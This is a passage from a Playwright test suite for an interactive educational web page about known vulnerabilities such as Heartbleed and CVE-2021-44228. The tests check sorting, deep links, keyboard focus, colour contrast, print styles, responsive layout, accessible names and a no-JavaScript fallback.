      await page.selectOption('#sort', value);
      const list = (await shown()).map((id) => cves.find((cve) => cve.id === id));
      assert.ok(list.every((cve, i) => i === 0 || order(list[i - 1], cve) <= 0), value);
    }
    const wrong = await page.evaluate(() => [...document.querySelectorAll('.flaw')].filter((row) => [...row.querySelectorAll('.links a[href^="https"]')].filter((link) => link.href.endsWith(row.id.toUpperCase())).length !== 2).map((row) => row.id));
    assert.deepEqual(wrong, [], 'both outside links carry the number of their own flaw');
    assert.equal(await page.locator('#dots i').count(), Math.round(catalog.records / catalog.listed));
    assert.equal(await page.locator('#dots .on').count(), 1);
    await close();
  });

  test('links to a flaw open it every time and take the keyboard along', async () => {
    const direct = await open({ hash: '#cve-2014-0160' });
    assert.ok(await direct.page.evaluate(() => document.getElementById('cve-2014-0160').open), 'a link from another site');
    await direct.page.waitForTimeout(200); // the page draws itself once more after it has loaded
    await direct.page.keyboard.press('Tab');
    assert.equal(await direct.page.evaluate(() => document.activeElement.closest('.flaw')?.id), 'cve-2014-0160', 'the keyboard starts there');
    await direct.close();

    const { page, bad, close } = await open();
    const focused = () => page.evaluate(() => document.activeElement.closest('.flaw')?.id ?? document.activeElement.id);
    const link = page.locator('#attack-run-text .tried a');
    await link.click();
    await page.waitForFunction(() => document.activeElement.closest('#cve-2021-44228'));
    await page.fill('#query', 'heartbleed');
    await link.click();
    await page.waitForFunction(() => document.activeElement.closest('#cve-2021-44228'));
    assert.ok(await page.locator('#cve-2021-44228').isVisible(), 'the same link again, although the search had hidden the flaw');
    await page.evaluate(() => { document.getElementById('cve-2014-0160').open = true; });
    await page.click('#cve-2014-0160 .quiet');
    assert.equal(await page.textContent('#flawName'), 'Heartbleed');
    assert.equal(await page.evaluate(() => document.activeElement.value), 'CVE-2014-0160', 'after "See number 25 on the wheel"');
    assert.deepEqual(bad, []);
    await close();
  });

  test('the keyboard focus is never hidden behind the header or the score', async () => {
    const { page, close } = await open({ viewport: { width: 1366, height: 650 } });
    await page.evaluate(() => scrollTo(0, document.body.scrollHeight));
    await page.locator('footer a').last().focus();
    const hidden = [];
    let steps = 0;
    let atStart = false;
    for (; steps < 400; steps++) {
      await page.keyboard.press('Shift+Tab');
      const at = await page.evaluate(() => {
        const node = document.activeElement;
        if (node === document.body) return null;
        const face = node.matches('.choices input') ? node.nextElementSibling : node;
        const box = face.getBoundingClientRect();
        const top = document.elementFromPoint(box.x + box.width / 2, box.y + box.height / 2);
        return { name: node.id || node.textContent.slice(0, 30) || `${node.name}:${node.value}`, covered: !top || (!!top.closest('.top, #rail') && !top.contains(face)) };
      });
      atStart = !at;
      if (atStart) break;
      if (at.covered) hidden.push(at.name);
    }
    assert.ok(atStart && steps > 100, `${steps} stops`);
    assert.deepEqual(hidden, []);
    await close();
  });

  test('works when storage is blocked, and in browsers from before 2024', async () => {
    const blocked = await open({ before: { run: () => Object.defineProperty(window, 'localStorage', { get() { throw new DOMException('blocked', 'SecurityError'); } }) } });
    await blocked.page.check('#do-update');
    assert.match(await blocked.page.textContent('#progress'), /^1 of 23 done/);
    assert.deepEqual(blocked.bad, []);
    await blocked.close();

    // Removes what arrived in 2023 and 2024.
    const run = () => { for (const name of ['toReversed', 'toSorted', 'toSpliced', 'with', 'findLast', 'findLastIndex']) delete Array.prototype[name]; };
    const { page, bad, close } = await open({ before: { run } });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.equal(await page.locator('.flaw').count(), cves.length);
    const styles = [...html.matchAll(/<style>([\s\S]*?)<\/style>/g)].map((match) => match[1].replace(/url\("[^"]*"\)/g, '')).join('');
    assert.doesNotMatch(styles, /light-dark\(|color-mix\(|\d(cq|dv|sv|lv)[whib]\b|@container|@layer|@scope|@starting-style|@property|:has\(|oklch\(/, 'no style that needs a fallback');
    assert.deepEqual(bad, []);
    await close();
  });

  test('can be seen, zoomed, heard and printed', async () => {
    for (const colorScheme of ['light', 'dark']) {
      const { page, close } = await open({ colorScheme });
      await finished(page);
      await page.keyboard.press('Tab');
      assert.equal(await page.evaluate(() => getComputedStyle(document.activeElement).outlineStyle), 'solid', 'the focused control has a ring');
      const colors = await page.evaluate(() => {
        const css = (selector, name) => getComputedStyle(document.querySelector(selector))[name];
        return { chosen: css('.choices input:checked + span', 'backgroundColor'), other: css('.choices input:not(:checked) + span', 'backgroundColor') };
      });
      assert.notEqual(colors.chosen, colors.other, 'the chosen answer looks different');

      // Every text on the page, against the color of the wall or card behind it. Paper is white,
      // except where the page asks for a background to be printed.
      const readable = async (paper) => {
        const { weak, checked } = await page.evaluate(contrasts, paper);
        assert.ok(checked > 700, `${checked} texts`);
        assert.deepEqual(weak, [], `every text has enough contrast, ${paper ? 'on paper' : colorScheme}`);
      };
      const contrasts = (paper) => {
        document.querySelectorAll('details').forEach((row) => { row.open = true; });
        const read = (color) => color.match(/[\d.]+/g).map(Number);
        const over = ([r, g, b, a = 1], ground) => [r, g, b].map((value, i) => value * a + ground[i] * (1 - a));
        const light = (color) => color.map((v) => v / 255).map((v) => (v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)).reduce((sum, v, i) => sum + v * [0.2126, 0.7152, 0.0722][i], 0);
        const behind = (node) => {
          if (!node) return [255, 255, 255];
          const { backgroundColor, printColorAdjust } = getComputedStyle(node);
          const color = read(backgroundColor);
          if (paper && printColorAdjust !== 'exact') return behind(node.parentElement);
          return over(color, color[3] === undefined ? [0, 0, 0] : behind(node.parentElement));
        };
        const weak = new Set();
        let checked = 0;
        const texts = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
        while (texts.nextNode()) {
          const node = texts.currentNode.parentElement;
          if (!texts.currentNode.data.trim() || node.closest('script, style, svg') || !node.checkVisibility()) continue;
          const { color, fontSize, fontWeight } = getComputedStyle(node);
          const large = parseFloat(fontSize) >= 24 || (parseFloat(fontSize) >= 18.66 && fontWeight >= 700);
          const ground = behind(node);
          const [high, low] = [light(over(read(color), ground)), light(ground)].sort((a, b) => b - a);
          const contrast = (high + 0.05) / (low + 0.05);
          checked += 1;
          if (contrast < (large ? 3 : 4.5)) weak.add(`${contrast.toFixed(2)} ${node.localName}.${node.className} ${texts.currentNode.data.trim().slice(0, 30)}`);
        }
        return { weak: [...weak], checked };
      };
      await readable(false);

      assert.deepEqual(await page.evaluate(() => [...document.fonts].map((font) => font.status)), Array(5).fill('loaded'));
      const thin = await page.evaluate(() => {
        const texts = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
        const thin = new Set();
        while (texts.nextNode()) {
          const { fontFamily, fontVariationSettings } = getComputedStyle(texts.currentNode.parentElement);
          if (fontFamily.startsWith('Bodoni') && texts.currentNode.data.trim() && !fontVariationSettings.includes('opsz')) thin.add(texts.currentNode.data.trim());
        }
        return [...thin];
      });
      assert.deepEqual(thin, [], 'the thin strokes of large letters can be seen on an ordinary screen');
      const blank = await page.evaluate(() => [...document.images].filter((image) => !image.complete || image.naturalWidth !== Number(image.getAttribute('width'))).map((image) => image.alt));
      assert.deepEqual(blank, [], 'every picture is drawn');
      for (const id of ['reading', 'found', 'stopped', 'progress', 'vectorNote']) assert.equal(await page.locator(`#${id}[aria-live], #${id}[role=status]`).count(), 1, `${id} is announced`);
      assert.equal(await page.locator('[aria-live] #flawText').count(), 1, 'so is the flaw on the wheel');
      assert.doesNotMatch(await page.getAttribute('meta[name=viewport]', 'content'), /user-scalable|maximum-scale/);
      await page.emulateMedia({ media: 'print' });
      for (const id of ['rail', 'wheel']) assert.ok(await page.locator(`#${id}`).isHidden(), `${id} is only for the screen`);
      const faint = await page.evaluate(() => ['#do-update', '.choices span', '#numbers span', '.bar', '#dots i', '.face i', '.flaw[open] .points'].filter((selector) => getComputedStyle(document.querySelector(selector)).printColorAdjust !== 'exact'));
      assert.deepEqual(faint, [], 'ticks, answers, bars, chips and cards are printed');
      assert.deepEqual(await page.evaluate(() => ['section', '#library', '.flaw[open]', '.lists'].map((selector) => getComputedStyle(document.querySelector(selector)).color)), Array(4).fill('rgb(0, 0, 0)'), 'in black');
      await readable(true);
      await close();
    }
  });

  test('fits a phone, a tablet and a desktop in both themes', async () => {
    for (const colorScheme of ['light', 'dark']) {
      for (const width of [320, 360, 720, 1200, 1600]) {
        const { page, close } = await open({ viewport: { width, height: 800 }, colorScheme });
        await page.evaluate(() => document.querySelectorAll('details').forEach((row) => { row.open = true; }));
        const over = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
        assert.ok(over <= 0, `${over}px too wide at ${width}px, ${colorScheme}`);
        // Something that hides what sticks out would also hide the mistake from the line above.
        const { cut, checked } = await page.evaluate(() => {
          const cut = new Set();
          let checked = 0;
          const texts = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
          while (texts.nextNode()) {
            const node = texts.currentNode;
            if (!node.data.trim() || node.parentElement.closest('script, style, noscript, svg, .scroll') || !node.parentElement.checkVisibility()) continue;
            let [left, right] = [0, document.documentElement.clientWidth];
            for (let box = node.parentElement; box; box = box.parentElement) {
              if (getComputedStyle(box).overflowX === 'visible') continue;
              const edge = box.getBoundingClientRect();
              [left, right] = [Math.max(left, edge.left), Math.min(right, edge.right)];
            }
            for (const { 0: word, index } of node.data.matchAll(/\S+/g)) {
              const range = document.createRange();
              range.setStart(node, index);
              range.setEnd(node, index + word.length);
              checked += 1;
              if ([...range.getClientRects()].some((part) => part.width > 0.5 && (part.left < left - 1 || part.right > right + 1))) cut.add(word);
            }
          }
          return { cut: [...cut], checked };
        });
        assert.ok(checked > 4000, `${checked} words`);
        assert.deepEqual(cut, [], `no word is cut off at ${width}px, ${colorScheme}`);
        await close();
      }
    }
  });

  test('no word is torn apart, and the chip on the table covers none', async () => {
    const { page, close } = await open();
    await finished(page);
    await page.evaluate(() => document.querySelectorAll('details').forEach((row) => { row.open = true; }));
    // Just below and above every width at which the table changes its layout
    for (const width of [320, 359, 360, 390, 639, 640, 679, 680, 760, 820, 999, 1000, 1175, 1176, 1600]) {
      await page.setViewportSize({ width, height: 800 });
      const { torn, room } = await page.evaluate(() => {
        const torn = [];
        const texts = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
        while (texts.nextNode()) {
          const node = texts.currentNode;
          if (node.parentElement.closest('script, style, noscript, pre, code:not(.facts code), svg') || !node.parentElement.checkVisibility()) continue;
          for (const { 0: word, index } of node.data.matchAll(/[^\s\u00a0\-\u2013/]+/g)) {
            const range = document.createRange();
            range.setStart(node, index);
            range.setEnd(node, index + word.length);
            const lines = new Set([...range.getClientRects()].filter((box) => box.width > 0.5).map((box) => Math.round(box.top)));
            if (lines.size > 1 && !(node.parentElement.matches('.tale p:first-child') && index === 0)) torn.push(word); // except the large first letter
          }
        }
        const box = (node) => { const range = document.createRange(); range.selectNodeContents(node); return range.getBoundingClientRect(); };
        const room = [...document.querySelectorAll('#numbers label:not(.green)')].map((label) => {
          const [number, name, points] = ['strong', '.name', 'small'].map((selector) => box(label.querySelector(selector)));
          const sameLine = name.top < number.bottom - 8 && name.left > number.right - 2;
          return points.left - (sameLine ? name : number).right;
        });
        return { torn, room: Math.min(...room) };
      });
      assert.deepEqual(torn, [], `at ${width}px`);
      assert.ok(room >= 24, `${room}px for a chip of 24px at ${width}px`);
    }
    await close();
  });

  test('every control has a name, and the advice works without JavaScript', async () => {
    const { page, close } = await open();
    await finished(page);
    const nameless = await page.evaluate(() =>
      [...document.querySelectorAll('button, input, select, textarea, a')]
        .filter((node) => !(node.labels?.[0] ?? node).textContent.trim() && !node.getAttribute('aria-label'))
        .map((node) => node.outerHTML.slice(0, 100)));
    assert.deepEqual(nameless, []);
    const groups = await page.evaluate(() => [...document.querySelectorAll('[role=radiogroup], [role=img], nav, fieldset')].filter((node) => !node.getAttribute('aria-label') && !node.querySelector(':scope > legend')).map((node) => node.outerHTML.slice(0, 100)));
    assert.deepEqual(groups, [], 'every group of controls says what it is for');
    const missing = await page.evaluate(() => [...document.querySelectorAll('a[href^="#"]')].map((a) => a.getAttribute('href').slice(1)).filter((id) => !document.getElementById(id)));
    assert.deepEqual(missing, [], 'every link on the page has a target');
    await close();
    const plain = await open({ javaScriptEnabled: false });
    assert.ok(await plain.page.locator('#hacked li').first().isVisible());
    assert.ok(await plain.page.locator('noscript p').isVisible());
    await plain.close();
  });
});
